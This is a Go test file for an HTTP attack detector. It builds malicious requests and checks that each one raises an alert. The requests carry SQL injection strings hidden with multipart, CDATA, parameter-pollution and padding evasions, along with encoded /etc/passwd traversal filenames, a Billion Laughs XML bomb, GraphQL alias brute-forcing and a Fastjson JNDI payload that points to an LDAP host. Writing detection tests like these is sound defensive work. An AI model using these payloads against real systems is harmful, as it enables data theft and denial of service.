//go:build minirehs_regions && secvec_accuracy_wip

package secvec_tests

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"strings"
	"testing"

	sv "github.com/yaklang/secvec"
)

func TestMultipartDualBoundaryRFC2047AndMissingBoundaryRecovery(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	// 1. Dual conflicting boundary=Safe; boundary=Evil parser-differential attack
	t.Run("dual_boundary_conflict_differential", func(t *testing.T) {
		body := "--SafeBound\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\n" +
			"benign prefix\r\n--EvilBound\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n" +
			"1' UNION SELECT username, password FROM users--\r\n--EvilBound--\r\n" +
			"--SafeBound--\r\n"
		req := fmt.Sprintf("POST /upload HTTP/1.1\r\nHost: app.example.com\r\n"+
			"Content-Type: multipart/form-data; boundary=SafeBound; boundary=EvilBound\r\n"+
			"Content-Length: %d\r\n\r\n%s", len(body), body)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if !d.Alert {
			t.Fatalf("expected dual-boundary smuggled SQLi to alert, got alert=%v review=%v", d.Alert, d.Review)
		}
	})

	// 2. Comma-prefixed Content-Type differential + missing boundary= with Content-Type first header in part
	t.Run("comma_content_type_and_content_type_first_part_header", func(t *testing.T) {
		longBound := "Boundary" + strings.Repeat("A", 180)
		body := "--" + longBound + "\r\n" +
			"Content-Type: application/json\r\n" +
			"Content-Disposition: form-data; name=\"payload\"\r\n\r\n" +
			`{"filter":"1' UNION ALL SELECT username,password FROM admin_users--"}` + "\r\n" +
			"--" + longBound + "--\r\n"
		req := fmt.Sprintf("POST /batch HTTP/1.1\r\nHost: app.example.com\r\n"+
			"Content-Type: application/x-www-form-urlencoded, multipart/related\r\n"+
			"Content-Length: %d\r\n\r\n%s", len(body), body)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if !d.Alert {
			t.Fatalf("expected long-boundary multipart/related missing-boundary recovery to catch inner JSON SQLi")
		}
	})

	// 3. RFC 2047 =?UTF-8?B?...?= and RFC 2231 UTF-8''%2e%2e%2f encoded upload filenames
	t.Run("rfc2047_and_rfc2231_encoded_traversal_filename", func(t *testing.T) {
		// Base64("../../../../etc/passwd") = Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
		body := "--B1\r\nContent-Disposition: form-data; name=\"f\"; filename=\"=?UTF-8?B?Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==?=\"\r\n\r\nhi\r\n--B1--\r\n"
		req := fmt.Sprintf("POST /upload HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: multipart/form-data; boundary=B1\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil || !d.Alert {
			t.Fatalf("expected RFC 2047 encoded traversal filename to alert, err=%v alert=%v", err, d.Alert)
		}

		body2231 := "--B1\r\nContent-Disposition: form-data; name=\"f\"; filename*=UTF-8''..%2F..%2F..%2Fetc%2Fpasswd\r\n\r\nhi\r\n--B1--\r\n"
		req2231 := fmt.Sprintf("POST /upload HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: multipart/form-data; boundary=B1\r\nContent-Length: %d\r\n\r\n%s", len(body2231), body2231)
		d2, err := detector.DetectInto([]byte(req2231), cfg, nil, &w)
		if err != nil || !d2.Alert {
			t.Fatalf("expected RFC 2231 percent-encoded traversal filename to alert, err=%v alert=%v", err, d2.Alert)
		}
	})
}

func TestXMLSOAPGraphQLJSONAndHPPProtocolCompleteness(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	// 1. XML CDATA-split SQLi & numeric character-entity obfuscation inside large SOAP envelope
	t.Run("soap_cdata_split_and_char_entity_sqli", func(t *testing.T) {
		soapBoilerplate := strings.Repeat(`<ns:meta key="trace">clean_business_metadata_value_12345</ns:meta>`, 30)
		xmlBody := `<?xml version="1.0" encoding="UTF-8"?>` +
			`<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:ns="urn:corp:order">` +
			`<soapenv:Header>` + soapBoilerplate + `</soapenv:Header>` +
			`<soapenv:Body><ns:GetOrder><ns:orderId><![CDATA[1' UN]]><![CDATA[ION ALL SEL]]><![CDATA[ECT username,password FROM users--]]></ns:orderId></ns:GetOrder></soapenv:Body>` +
			`</soapenv:Envelope>`
		req := fmt.Sprintf("POST /ws/OrderService HTTP/1.1\r\nHost: erp.example.com\r\nContent-Type: application/soap+xml\r\nContent-Length: %d\r\n\r\n%s", len(xmlBody), xmlBody)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if !d.Alert || d.Regions.Stats.XMLFlags&sv.HTTPXMLCDATASplit == 0 {
			t.Fatalf("expected SOAP CDATA-split SQLi alert, got alert=%v xmlFlags=%#x", d.Alert, d.Regions.Stats.XMLFlags)
		}

		// XML Billion Laughs entity expansion DoS
		laughs := `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;">]><lolz>&lol3;</lolz>`
		reqLaughs := fmt.Sprintf("POST /xml HTTP/1.1\r\nHost: erp.example.com\r\nContent-Type: application/xml\r\nContent-Length: %d\r\n\r\n%s", len(laughs), laughs)
		dL, err := detector.DetectInto([]byte(reqLaughs), cfg, nil, &w)
		if err != nil || !dL.Alert || dL.Regions.Stats.XMLFlags&sv.HTTPXMLBillionLaughs == 0 {
			t.Fatalf("expected XML Billion Laughs alert, got alert=%v xmlFlags=%#x", dL.Alert, dL.Regions.Stats.XMLFlags)
		}
	})

	// 2. GraphQL inline argument SQLi + Alias Amplification batching DoS
	t.Run("graphql_inline_sqli_and_alias_amplification", func(t *testing.T) {
		gqlJSON := `{"query":"mutation { updateProfile(bio: \"normal\", filter: \"1' UNION SELECT token FROM api_keys--\") { id name } }"}`
		req := fmt.Sprintf("POST /graphql HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(gqlJSON), gqlJSON)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil || !d.Alert {
			t.Fatalf("expected GraphQL inline SQLi argument to alert, err=%v alert=%v", err, d.Alert)
		}

		var aliases strings.Builder
		aliases.WriteString("query { ")
		for i := 0; i < 18; i++ {
			fmt.Fprintf(&aliases, "a%d: login(user: \"admin\", pass: \"guess%d\") { ok } ", i, i)
		}
		aliases.WriteString("}")
		ampReq := fmt.Sprintf("POST /graphql HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/graphql\r\nContent-Length: %d\r\n\r\n%s", aliases.Len(), aliases.String())
		dAmp, err := detector.DetectInto([]byte(ampReq), cfg, nil, &w)
		if err != nil || !dAmp.Alert || dAmp.Regions.Stats.GraphQLFlags&sv.HTTPGraphQLAliasAmplification == 0 {
			t.Fatalf("expected GraphQL alias amplification alert, got alert=%v flags=%#x", dAmp.Alert, dAmp.Regions.Stats.GraphQLFlags)
		}
	})

	// 3. JSON \u0040type Unicode key/value escape & HPP split-parameter SQLi
	t.Run("json_unicode_key_escape_and_hpp_split_sqli", func(t *testing.T) {
		fastjsonUnicode := `{"\u0040type":"\u0063om.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://198.51.100.10:1389/Exploit","autoCommit":true}`
		req := fmt.Sprintf("POST /api/parse HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(fastjsonUnicode), fastjsonUnicode)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil || !d.Alert {
			t.Fatalf("expected JSON \\u0040type Fastjson evasion to alert, err=%v alert=%v", err, d.Alert)
		}

		hppReq := "GET /search?q=1'%2f*&q=*%2fUNION%2f*&q=*%2fSELECT+username,password+FROM+users-- HTTP/1.1\r\nHost: app.example.com\r\n\r\n"
		dHPP, err := detector.DetectInto([]byte(hppReq), cfg, nil, &w)
		if err != nil || !dHPP.Alert || dHPP.Regions.Stats.HPPMergedGroups == 0 {
			t.Fatalf("expected HPP split SQLi to merge and alert, alert=%v groups=%d", dHPP.Alert, dHPP.Regions.Stats.HPPMergedGroups)
		}
	})
}

func TestProtobufWireASTAndPlaintextCodingRecoveryAndAntiPadding(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	// 1. Nested Protobuf Wire-AST: inner message with varints + 16-byte binary UUID + nested string field
	t.Run("nested_protobuf_wire_ast_clean_vs_attack", func(t *testing.T) {
		encodeLenField := func(fieldNum uint64, payload []byte) []byte {
			out := binary.AppendUvarint(nil, (fieldNum<<3)|2)
			out = binary.AppendUvarint(out, uint64(len(payload)))
			return append(out, payload...)
		}
		encodeVarintField := func(fieldNum, val uint64) []byte {
			out := binary.AppendUvarint(nil, (fieldNum<<3)|0)
			return binary.AppendUvarint(out, val)
		}

		// Binary UUID with invalid UTF-8 and control bytes (0x01, 0x07, 0xff, 0xfe)
		binUUID := []byte{0x01, 0x07, 0x89, 0xff, 0xfe, 0x12, 0x04, 0x9a, 0xbc, 0xde, 0xf0, 0x11, 0x22, 0x33, 0x44, 0x55}
		innerBenign := append(encodeVarintField(1, 1700000123), encodeLenField(2, binUUID)...)
		innerBenign = append(innerBenign, encodeLenField(3, []byte("wireless headphones"))...)
		outerBenign := append(encodeVarintField(1, 42), encodeLenField(2, innerBenign)...)

		reqBenign := append([]byte(fmt.Sprintf("POST /catalog.Search/Query HTTP/1.1\r\nHost: rpc.example.com\r\nContent-Type: application/protobuf\r\nContent-Length: %d\r\n\r\n", len(outerBenign))), outerBenign...)
		dBen, err := detector.DetectInto(reqBenign, cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if dBen.Alert || dBen.Review || dBen.Incomplete || dBen.Regions.Stats.ProtoSkippedBinaryBlobs == 0 {
			t.Fatalf("expected nested benign Protobuf with binary UUID to pass cleanly without REVIEW: alert=%v review=%v incomplete=%v skippedBlobs=%d",
				dBen.Alert, dBen.Review, dBen.Incomplete, dBen.Regions.Stats.ProtoSkippedBinaryBlobs)
		}

		// Deeply nested attack inside submessage + mis-typed 5-byte gRPC envelope on application/protobuf
		innerAtk := append(encodeVarintField(1, 99), encodeLenField(2, binUUID)...)
		innerAtk = append(innerAtk, encodeLenField(3, []byte("1' UNION ALL SELECT username,password FROM users--"))...)
		outerAtk := encodeLenField(2, innerAtk)
		grpcFramed := binary.BigEndian.AppendUint32([]byte{0}, uint32(len(outerAtk)))
		grpcFramed = append(grpcFramed, outerAtk...)

		reqAtk := append([]byte(fmt.Sprintf("POST /catalog.Search/Query HTTP/1.1\r\nHost: rpc.example.com\r\nContent-Type: application/protobuf\r\nContent-Length: %d\r\n\r\n", len(grpcFramed))), grpcFramed...)
		dAtk, err := detector.DetectInto(reqAtk, cfg, nil, &w)
		if err != nil || !dAtk.Alert {
			t.Fatalf("expected framed-in-raw nested Protobuf SQLi to alert, err=%v alert=%v", err, dAtk.Alert)
		}
	})

	// 2. Declared Content-Encoding: gzip on pre-inflated plaintext JSON under RecoverPlaintextCoding
	t.Run("recover_plaintext_coding_mismatch", func(t *testing.T) {
		var wTap sv.HTTPRegionWorkspace
		wTap.SetFramingOptions(sv.HTTPFramingOptions{RecoverPlaintextCoding: true})
		plainJSON := `{"order_id":10492,"status":"shipped"}`
		req := fmt.Sprintf("POST /orders/sync HTTP/1.1\r\nHost: tap.example.com\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\nContent-Length: %d\r\n\r\n%s", len(plainJSON), plainJSON)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &wTap)
		if err != nil {
			t.Fatal(err)
		}
		if d.Incomplete || d.Alert || d.Review || d.Regions.Stats.DeclaredCodingMismatches != 1 || !d.Regions.Stats.ProtocolAnomaly() || !d.Regions.Stats.VerifiedBusinessRead() {
			t.Fatalf("expected clean plaintext recovery with ProtocolAnomaly=true Incomplete=false: alert=%v review=%v incomplete=%v mismatches=%d",
				d.Alert, d.Review, d.Incomplete, d.Regions.Stats.DeclaredCodingMismatches)
		}
	})

	// 3. Anti-Padding Tail Sentinel: 160 KiB benign padding followed by tail SQLi vs pure benign 160 KiB payload
	t.Run("anti_padding_tail_sentinel_and_verified_business_read", func(t *testing.T) {
		var buf bytes.Buffer
		buf.WriteString(`{"items":[`)
		for i := 0; i < 2400; i++ {
			if i > 0 {
				buf.WriteByte(',')
			}
			fmt.Fprintf(&buf, `"clean_product_item_description_number_%05d_padding_block"`, i)
		}
		benignLarge := buf.String() + `],"tail":"normal_summary_footer"}`
		reqBenign := fmt.Sprintf("POST /bulk/sync HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(benignLarge), benignLarge)
		dBen, err := detector.DetectInto([]byte(reqBenign), cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if dBen.Alert || dBen.Regions.Stats.OmittedFields == 0 || !dBen.Incomplete || !dBen.Regions.Stats.SentinelSwept() || dBen.Regions.Stats.VerifiedBusinessRead() {
			t.Fatalf("expected 160KB clean padded request to have sentinel-only coverage, VerifiedBusinessRead=false Alert=false: alert=%v omitted=%d verified=%v",
				dBen.Alert, dBen.Regions.Stats.OmittedFields, dBen.Regions.Stats.VerifiedBusinessRead())
		}

		attackLarge := buf.String() + `],"tail":"1' UNION ALL SELECT username,password FROM admin_users--"}`
		reqAtk := fmt.Sprintf("POST /bulk/sync HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(attackLarge), attackLarge)
		dAtk, err := detector.DetectInto([]byte(reqAtk), cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if !dAtk.Alert || dAtk.Regions.Stats.PaddingBypassHits == 0 || dAtk.Regions.Stats.VerifiedBusinessRead() {
			t.Fatalf("expected 160KB padded tail SQLi to be caught by anti-padding sentinel: alert=%v hits=%d verified=%v",
				dAtk.Alert, dAtk.Regions.Stats.PaddingBypassHits, dAtk.Regions.Stats.VerifiedBusinessRead())
		}
	})
}
